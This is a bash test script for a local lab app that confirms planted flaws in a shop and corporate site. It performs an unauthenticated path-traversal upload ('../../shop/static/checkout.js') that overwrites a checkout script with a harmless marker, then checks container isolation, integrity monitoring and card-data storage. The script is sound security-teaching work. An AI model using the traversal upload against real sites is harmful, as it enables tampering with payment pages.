#!/usr/bin/env bash
# 脆弱な main 構成で、4つの観点の問題がすべて再現することを確かめる（127.0.0.1 の手元環境専用）。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-24200}"
BASE_URL="http://127.0.0.1:${PORT}"
TEST_PAN="4111111111111111"
TEST_CVC="987"
TEST_EXP="11/31"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

fail() {
  echo "FAIL: $*" >&2
  exit 1
}

echo "=== [0] Waiting for service readiness (${BASE_URL}/shop/ready, /corp/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  shop_resp="$(curl -fsS -m 2 "${BASE_URL}/shop/ready" 2>/dev/null || true)"
  corp_resp="$(curl -fsS -m 2 "${BASE_URL}/corp/ready" 2>/dev/null || true)"
  if echo "$shop_resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-lab-d178-shop" else 1)' 2>/dev/null \
    && echo "$corp_resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-lab-d178-corp" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-lab-d178 shop/corp did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

echo "=== [1] Entry: unauthenticated upload with path traversal overwrites the shop's checkout.js ==="
nonce="$(python3 -c 'import secrets; print(secrets.token_hex(6))')"
marker="LAB-TAMPER-MARKER-${nonce}"
curl -fsS -m 5 "${BASE_URL}/shop/static/checkout.js" > "$TMP_DIR/before.js"
if grep -q "$marker" "$TMP_DIR/before.js"; then
  fail "marker already present before the upload"
fi
{
  printf '// %s : harmless teaching marker (not a real malicious program)\n' "$marker"
  cat "$TMP_DIR/before.js"
} > "$TMP_DIR/tampered.js"
enc_name="$(python3 -c 'import urllib.parse; print(urllib.parse.quote("../../shop/static/checkout.js", safe=""))')"
code="$(curl -s -o "$TMP_DIR/upload.json" -w '%{http_code}' -m 5 -X PUT \
  --data-binary @"$TMP_DIR/tampered.js" "${BASE_URL}/corp/admin/media?name=${enc_name}")"
if [[ "$code" != "201" ]]; then
  fail "expected unauthenticated traversal upload to return 201 on vulnerable main, got ${code}"
fi
curl -fsS -m 5 "${BASE_URL}/shop/static/checkout.js" > "$TMP_DIR/after.js"
if ! grep -q "$marker" "$TMP_DIR/after.js"; then
  fail "checkout.js served by the shop does not contain the marker"
fi
curl -fsS -m 5 "${BASE_URL}/shop/checkout" > "$TMP_DIR/checkout.html"
if ! grep -q "/shop/static/checkout.js" "$TMP_DIR/checkout.html"; then
  fail "checkout page does not load /shop/static/checkout.js"
fi
echo "REPRODUCED [1]: corp upload without admin token wrote ../../shop/static/checkout.js; the checkout page now serves the tampered file."

echo "=== [2] Infra: corp and shop share a writable volume, corp reaches the shop DB, shop runs as root ==="
corp_cid="$(docker compose ps -q corp)"
shop_cid="$(docker compose ps -q shop)"
if [[ -z "$corp_cid" || -z "$shop_cid" ]]; then
  fail "corp/shop containers not found in this compose project"
fi
python3 - "$corp_cid" "$shop_cid" <<'PY'
import json, subprocess, sys

def mounts(cid):
    return json.loads(subprocess.check_output(["docker", "inspect", "-f", "{{json .Mounts}}", cid], text=True))

def keys(cid):
    out = set()
    for m in mounts(cid):
        if m.get("Type") == "volume" and m.get("RW"):
            out.add(("volume", m.get("Name")))
        elif m.get("Type") == "bind" and m.get("RW"):
            out.add(("bind", m.get("Source")))
    return out

shared = keys(sys.argv[1]) & keys(sys.argv[2])
if not shared:
    sys.exit("FAIL: expected corp and shop to share a writable mount on vulnerable main")
print(f"shared writable mounts: {sorted(shared)}")
PY
probe="$(docker compose exec -T corp python3 -c 'import socket
try:
    socket.create_connection(("db", 5432), timeout=3).close()
    print("PROBE=reachable")
except Exception as e:
    print("PROBE=blocked:" + type(e).__name__)')"
if [[ "$probe" != "PROBE=reachable" ]]; then
  fail "expected corp to reach db:5432 on vulnerable main, got '${probe}'"
fi
shop_uid="$(docker compose exec -T shop python3 -c 'print([l.split()[1] for l in open("/proc/1/status") if l.startswith("Uid:")][0])')"
if [[ "$shop_uid" != "0" ]]; then
  fail "expected shop PID 1 to run as root on vulnerable main, got uid=${shop_uid}"
fi
echo "REPRODUCED [2]: corp/shop share a writable volume, corp reaches db:5432, and shop runs as uid 0."

echo "=== [3] Monitoring: no pinned hash on the checkout page, no integrity scan, no alert recorded ==="
if grep -qi "integrity=" "$TMP_DIR/checkout.html"; then
  fail "checkout page already pins the script with an integrity attribute"
fi
scan_code="$(curl -s -o /dev/null -w '%{http_code}' -m 5 -X POST -H "X-Ops-Token: ops_demo_token" "${BASE_URL}/shop/ops/integrity-scan")"
if [[ "$scan_code" != "404" ]]; then
  fail "expected no integrity scan endpoint (404) on vulnerable main, got ${scan_code}"
fi
alerts="$(docker compose exec -T db psql -U postgres -d lab_shop -t -A -c "SELECT count(*) FROM lab_integrity_alerts;")"
if [[ "$alerts" != "0" ]]; then
  fail "expected 0 integrity alerts on vulnerable main, got ${alerts}"
fi
echo "REPRODUCED [3]: tampered checkout.js is served with no pinned hash, no scan endpoint, and 0 alerts."

echo "=== [4] Card data: the shop stores and logs full card number / expiry / security code ==="
cat > "$TMP_DIR/order.json" <<JSON
{"item_code": "LAB-ITEM-01", "quantity": 1, "customer_name": "山田 太郎",
 "customer_email": "taro.yamada@example.invalid", "customer_phone": "090-0000-0011",
 "shipping_address": "東京都サンプル区1-1-1", "card_holder": "TARO YAMADA",
 "card_number": "${TEST_PAN}", "card_exp": "${TEST_EXP}", "card_cvc": "${TEST_CVC}"}
JSON
code="$(curl -s -o "$TMP_DIR/order_resp.json" -w '%{http_code}' -m 5 -X POST \
  -H "Content-Type: application/json" --data-binary @"$TMP_DIR/order.json" "${BASE_URL}/shop/api/checkout")"
if [[ "$code" != "201" ]]; then
  fail "expected checkout to return 201, got ${code}"
fi
stored="$(docker compose exec -T db psql -U postgres -d lab_shop -t -A -c \
  "SELECT count(*) FROM lab_orders WHERE card_number = '${TEST_PAN}' AND card_cvc = '${TEST_CVC}' AND card_exp = '${TEST_EXP}';")"
if [[ "$stored" -lt 1 ]]; then
  fail "expected full card data to be stored in lab_orders on vulnerable main"
fi
if ! docker compose logs --no-color shop 2>/dev/null | grep -q "$TEST_PAN"; then
  fail "expected the full card number in shop logs on vulnerable main"
fi
echo "REPRODUCED [4]: full card number, expiry and security code are stored in lab_orders (rows=${stored}) and written to the shop log."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
